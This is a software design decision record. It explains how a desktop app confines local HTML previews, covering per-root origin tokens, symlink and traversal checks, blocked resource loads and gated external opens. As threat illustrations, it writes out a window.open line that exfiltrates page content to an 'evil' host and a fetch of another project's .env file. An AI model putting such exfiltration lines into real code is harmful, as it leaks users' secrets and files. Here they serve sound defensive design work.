# ADR 0005 — A confined `conduit-preview:` scheme for rendering local HTML

**Status:** accepted · **Date:** 2026-09-18
**Spec:** `docs/specs/archive/2026-09-18-html-document-viewing.md` · **Plan:** `docs/plans/2026-09-18-html-document-viewing.plan.md`

## Context

Conduit could open an `.html` file in Monaco but never render it. Measured before the work
started: opening one mounts the code editor and nothing else — no viewer chrome, no rendered
surface, not even the `.docpage` document treatment Markdown gets. The only affordance was an
`Open in browser` row sitting last in the tab menu, whose justifying comment read *"HTML files
have no faithful in-editor render (the in-app webview is http(s)-only by design)"*.

That comment was accurate. The `<webview>` guest used by the in-app browser refuses a non-http(s)
`src` at three independent layers: `normalizeUrl` in the renderer, `hardenWebviewPrefs` at
`will-attach-webview`, and an app-level `will-navigate` guard. Measured: submitting a `file://`
URL to the browser prompt leaves the modal open and mounts zero guests, silently.

The refusal exists for a good reason. A guest that can load `file://` is a guest that can read
the disk, and confinement would have to be enforced by the renderer promising to only pass safe
paths — the wrong side of the trust boundary.

The alternative considered and rejected was rendering sanitized HTML inline, the way the Markdown
viewer does (`rehype-raw` → `rehype-sanitize`). It cannot render a real page: it strips the
scripts, cannot resolve relative assets, and the renderer's CSP is `default-src 'none'` with no
`frame-src`, so an iframe path is closed too. A "preview" that silently drops half the document
is worse than no preview.

## Decision

Render local HTML in a `<webview>` guest over a **new privileged scheme**, `conduit-preview:`,
with confinement moved **into the main process**.

1. **One opaque token per workspace root is the URL host.**
   `conduit-preview://<rootToken>/<path-below-that-root>`, tokens minted per app run, resolved
   through a `token → root` table the renderer never sees. Each root is therefore its own web
   origin.

   The first draft used the **volume** as the host (`conduit-preview://g/...`). That makes an
   entire drive a single origin: a previewed page could `fetch('conduit-preview://g/other-project/.env')`,
   be same-origin, pass the root check, and read it. Every file in every open root would have
   been readable by any previewed page — including a page an agent wrote into the workspace,
   which is the motivating use case. One token per root means the browser refuses a cross-root
   read before our handler is consulted. Within a single root a page can read that root's files,
   which is correct: it is the project you opened.

2. **The scheme is registered `standard: true, secure: true, supportFetchAPI: true,
   corsEnabled: false`, before `app.ready`.** Without `standard`, the URL is not hierarchical,
   relative resolution does not work, and the origin is opaque — which the guest's forced
   `webSecurity: true` would then use to block every subresource. The entire URL shape depends
   on this registration.

3. **Confinement is enforced only in the main process**, per request, against **the token's
   own root** — `isInsideRoot(abs, root)` **and** `isInsideRoot(realPathLeaf(abs), root)`, with
   that root still open. Both, because `isInsideRoot` is purely lexical: it catches `../..` and
   does **not** catch a symlink escape, which is what `realPathLeaf` exists for. A known limit:
   a hard link inside a root to a file elsewhere has no other "real" path, so realpath cannot
   detect it — accepted, since page content has no way to create one.

   *Amended 2026-09-30:* this first shipped checking against **every** open root
   (`isInsideAnyRoot(…, roots())`, the pair `fs-dnd`/`fs-import` use). That kept §1's promise
   only for cross-origin reads: a junction inside root A pointing at root B, or one decoded
   segment carrying an encoded separator out of A into a sibling B, was served under A's
   origin — same-origin to A's page, so the browser never objects. The precheck
   (`html:canPreview`) applies the same per-root rule and refuses such a path rather than
   re-homing it under B's token; where open roots nest, it names the deepest one that passes, so
   a project inside an open enclosing folder never gets the enclosing folder's origin. Pinned by `apps/engine/workbench/preview/confine-origin.test.ts` and
   `test/e2e/scenarios/document-viewers/preview-origin.e2e.mjs`.

   *Amended 2026-12-26:* a root can itself be a link (`/tmp` is one on a Mac), and then the real
   path of every file in it is outside the root's name, so nothing was served. The real path is now
   held to the root's **real** path. That path is resolved once, when the token is made, and kept
   with the token: a link that is pointed elsewhere later serves nothing under the old token. Both
   checks stay, each against the token's own root, and a root that can't be resolved is refused. The
   token's first half names the root and its second half the folder it led to, so a restarted
   engine, which keeps no list, still refuses a link that moved. Pinned by the same unit test.

   *Amended 2026-12-26, second:* a preview is refused when the file's real location can't be
   confirmed. Desktop opens the file the way the remote channel does (`openResolved`) and applies
   the size limit to the opened file.

4. **Traversal is refused at the parse boundary, and the parse is hand-written.** Measured: the
   WHATWG `URL` parser collapses dot segments before anything can inspect them — `.../a/../b`,
   `.../a/%2e%2e/b` and `.../a/%2E%2E/b` all yield pathname `/b`. A traversal check built on
   `URL` would be decorative.

   *Amended 2026-09-30:* the parse also refuses any segment that, decoded once, holds `/`, `\`,
   `:` or NUL, so every segment names exactly one entry below the root. §3's per-root check had
   already made an encoded separator harmless; this refuses it before any path is built. `%252F`
   decodes once, to the literal name `%2F`. Consequence: a file whose name contains `:` (legal
   off Windows) is not previewable.

5. **Scripts in the previewed page run, and the page's resource loads are blocked by default.**
   The pair is the whole safety argument. A preview that cannot run the page's own JS renders a
   broken document, so blocking scripts was not an option; unrestricted network access alongside
   running scripts would let a page that read your disk post it anywhere. Blocked loads raise a
   bar naming the host, with an `Allow` that lifts the block for **that guest only** — the same
   block-then-offer shape the Markdown viewer already uses for remote images.

6. **The allow flag is keyed on the guest's `webContentsId`, not on the document.**
   `session.fromPartition()` returns one process-global session accepting one request listener,
   and Conduit is multi-window. A per-document flag was unimplementable: allowing a report in one
   window would have unblocked an unrelated one in another, and the notice could only have been
   broadcast to every window. The host owns the flag because the host is the enforcement point.

7. **External opens from a preview guest are gated like a blocked resource.** Routing them to
   `shell.openExternal` passes the full URL **including its query string**, so
   `window.open('https://evil/?d=' + btoa(document.documentElement.outerHTML))` would exfiltrate
   with nothing blocked and no bar shown. `HandlerDetails` carries no user-gesture flag, so a
   click and a script are indistinguishable; the gate is the only honest answer.

8. **The guest runs in an in-memory partition**, never `persist:webview`, so a repo's page never
   shares cookies, storage or cache with pages browsed in the in-app browser.

9. **A host precheck answers before any `src` is set.** A `<webview>` fires `did-fail-load` for
   network-level failure only — an HTTP error status just renders as a page, and the host never
   learns the code. Every error state therefore needs a signal that exists *before* the load, so
   the renderer asks `html:canPreview(path)` and renders the typed reason. The handler still
   returns real statuses as defence in depth for sub-resources, which have no precheck.

## Consequences

**What is now reachable.** A local HTML document renders with its own CSS, images and scripts,
relative paths resolving against the URL with no injected `<base>`. `http(s)` browser tabs are
untouched: the guest navigation guard is *session-aware* rather than globally widened, so only a
preview guest may navigate a preview URL.

**What is still refused.** `file:`, `data:`, `javascript:` and every other scheme, at the same
three layers as before. A path outside every open workspace root, and a symlink that leaves one.
A UNC path, which has no token mapping in v1. Anything over an 8 MB document cap.

**What this explicitly does NOT claim.** "The network is blocked" means **resource loads are
blocked**. `webRequest` cannot reach WebRTC, and it cannot see `dns-prefetch`/`preconnect`
hostname leaks. Those remain open, and a page that wants to signal a hostname to a server it
controls can still do so. The control that matters is that a page cannot *exfiltrate content*
without the user allowing a host by name.

**The invariant this changes.** `apps/desktop/main/workbench/webview-guard.ts` previously stated http(s)-only as *the*
rule, pinned by `test/unit/webview-guard.test.ts`. It now admits exactly one more scheme. The
resulting guarantee is **stronger**, not weaker, than what it replaces: confinement moved from
"the renderer promises to pass only http(s)" to "the host resolves every byte through a root
table and refuses anything else". The guard's tests pin the old volume-shaped URL as *refused*,
so a malformed token fails closed.

**Where the confinement lives, for whoever reads this next.** `apps/engine/workbench/preview/confine.ts`, and
nowhere else. The Electron app asks the engine on every load and then reads the one file it was given.
A browser on another device gets the same decision over a `preview` channel, limited further to the
projects its person can read. Tokens derive from a key each machine keeps in its profile, so a page
stays valid when the engine restarts. Nothing in the renderer is load-bearing for it. A change there that looks like a
convenience — resolving a path in the renderer, widening the token check, allowing a second
scheme — is a security change.

**Cost accepted.** One OS process per previewed tab, and only the active document's guest stays
mounted, so returning to a preview tab reloads it. The in-memory session is not cleared for the
life of the app run, so it accumulates cache from every host the user allowed; "in-memory" here
means "never written to disk", not "discarded per tab".

## Amendment · Desktop previews from a signed-in Engine

Desktop can render a readable HTML file and its relative assets from another Engine. Main mints
a fresh random alias for each opened guest and binds it to the window, machine, Engine root token,
and workbench channel. Main claims the matching guest during Electron's creation event before its
first navigation. The alias supplies the guest's origin. The destination and root come from
the authenticated reply in main. Closing the guest or losing the channel revokes the alias and
cancels its reads. A reconnect opens a fresh alias.

Only the bound guest may use the alias, and only for GET or HEAD. The URL parser validates the path
before the Engine applies root confinement and access checks again. Desktop permits up to four
read requests at a time per preview, with at most 180 KiB per read and 8 MiB per file. It validates
the bytes and MIME type and sets its own response headers. Remote responses use no-store. The
local preview route retains its existing behavior.

The remote guest starts with network access blocked. Allow never reaches this computer or its local
network: loopback, `*.localhost`, unspecified, private, carrier-grade NAT, link-local and `*.local`
destinations stay blocked, including names whose lookup returns any such address. The rule is
`isLoopbackHost`/`isPrivateHost` in `packages/protocol/network/localhost-page.ts`. A failed lookup is
blocked. The guest disables non-proxied WebRTC UDP. A hostname can
still change between Desktop's lookup and Chromium's connection. The policy does not pin that
connection's address.
